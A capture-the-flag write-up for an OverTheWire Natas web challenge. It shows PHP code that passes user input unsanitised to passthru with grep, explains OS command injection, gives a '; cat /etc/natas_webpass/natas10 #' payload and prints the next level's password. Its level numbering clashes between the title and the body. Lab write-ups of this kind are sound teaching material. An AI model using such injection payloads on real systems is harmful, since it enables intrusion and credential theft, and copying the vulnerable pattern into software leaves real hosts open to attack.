# overthewire.org-natas-web-CTF
# CTF Name : overthewire.org | natas
# Category : web exploitation
# Challenge Name : Natas Level 7 → Level 8
# Description
Username: natas9
URL:      http://natas9.natas.labs.overthewire.org
# get flag
we have this webpage over her and we have input field and they went us to Find words containing
<img width="1599" height="777" alt="1" src="https://github.com/user-attachments/assets/75691a9a-8e3b-4abc-8799-5e1a29b8235e" />
and we see button for View sourcecode let's take look and we see this php code
<img width="1599" height="785" alt="2" src="https://github.com/user-attachments/assets/4cd76fe4-8622-4afc-b485-417a4fa6190f" />

          <?
          $key = "";

          if(array_key_exists("needle", $_REQUEST)) {
              $key = $_REQUEST["needle"];
          }

          if($key != "") {
          passthru("grep -i $key dictionary.txt");
          }
          ?>
and we see grep is os Commend for linux and when take look passthru function is system command function 
and this is likely os command injection vulnerability

# OS command injection vulnerability
is a security flaw that lets an attacker run arbitrary operating system commands on a host server through a vulnerable application
# exploit
we use this payload 

    ; cat /etc/natas_webpass/natas10 #

cat is linux command for read file like txt file and 

    /etc/natas_webpass/natas10 
is file path for natas10 file
<img width="1599" height="732" alt="3" src="https://github.com/user-attachments/assets/0684988d-a773-413b-ac5a-cd3292271c29" />
EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv

get flag!

